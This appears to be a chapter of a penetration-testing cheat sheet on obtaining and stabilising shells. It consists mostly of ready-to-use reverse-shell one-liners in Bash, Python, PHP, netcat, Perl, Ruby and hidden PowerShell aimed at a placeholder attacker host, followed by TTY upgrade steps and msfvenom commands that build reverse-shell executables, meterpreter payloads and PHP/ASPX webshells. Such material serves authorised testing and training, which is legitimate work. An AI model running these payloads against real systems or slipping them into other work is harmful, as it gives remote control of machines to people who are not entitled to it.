# 10 — Shells & Payloads — Getting a Stable Shell

[← Back to index](README.md)

## 10.1 Reverse Shell One-Liners

```bash
# Bash
bash -i >& /dev/tcp/ATTACKER/4444 0>&1
bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'

# Python3
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'

# PHP
php -r '$sock=fsockopen("ATTACKER",4444);exec("/bin/sh -i <&3 >&3 2>&3");'

# Netcat (mkfifo — no -e required)
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc ATTACKER 4444 >/tmp/f

# Perl
perl -e 'use Socket;$i="ATTACKER";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i")'

# Ruby
ruby -rsocket -e 'f=TCPSocket.open("ATTACKER",4444).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
```

```powershell
# Windows PowerShell
powershell -NoP -NonI -W Hidden -Exec Bypass -c "$c=New-Object Net.Sockets.TCPClient('ATTACKER',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);$sb2=$o+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sb,0,$sb.Length)}"
```

## 10.2 Shell Stabilisation

```bash
# Python PTY upgrade
python3 -c 'import pty; pty.spawn("/bin/bash")'

# Full TTY (best — gives tab completion, Ctrl+C, arrow keys)
# Step 1: spawn pty
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Step 2: background with Ctrl+Z
# Step 3: on attacker:
stty raw -echo; fg
# Step 4: back in shell:
reset
export TERM=xterm
export SHELL=/bin/bash
stty rows 50 columns 220

# socat (cleanest full TTY)
# Attacker: socat file:`tty`,raw,echo=0 tcp-listen:4444
# Target:   socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER:4444

# script command
script /dev/null -c bash
```

## 10.3 msfvenom Payloads

```bash
# Linux reverse shell (ELF)
msfvenom -p linux/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f elf -o shell
msfvenom -p linux/x86/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f elf -o shell32

# Windows reverse shell (EXE)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f exe -o shell.exe

# Windows meterpreter
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=ATTACKER LPORT=4444 -f exe -o met.exe

# PHP webshell
msfvenom -p php/reverse_php LHOST=ATTACKER LPORT=4444 -f raw -o shell.php

# ASPX webshell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f aspx -o shell.aspx

# Exclude bad characters
msfvenom -p windows/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -b '\x00\x0a\x0d' -f c

# Start multi/handler listener
msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD linux/x64/shell_reverse_tcp; set LHOST tun0; set LPORT 4444; set ExitOnSession false; run -j'
```

---

[← Prev: 09 — File Transfers](09-file-transfers.md) | [Next: 11 — Linux Privilege Escalation →](11-linux-privilege-escalation.md)
